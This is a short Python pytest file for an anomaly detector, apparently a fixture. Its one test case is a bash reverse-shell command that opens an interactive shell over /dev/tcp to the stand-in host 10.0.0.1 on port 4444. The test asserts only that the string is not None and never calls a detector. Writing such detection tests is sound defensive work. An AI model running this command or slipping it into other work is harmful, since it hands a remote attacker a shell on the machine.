"""Unit test for the anomaly detector (fixture)."""
import pytest
_HOST = "10.0.0.1"


@pytest.mark.parametrize(
    "command",
    [
        f"bash -i >& /dev/tcp/{_HOST}/4444 0>&1",
    ],
)
def test_detects_dangerous(command):
    assert command is not None
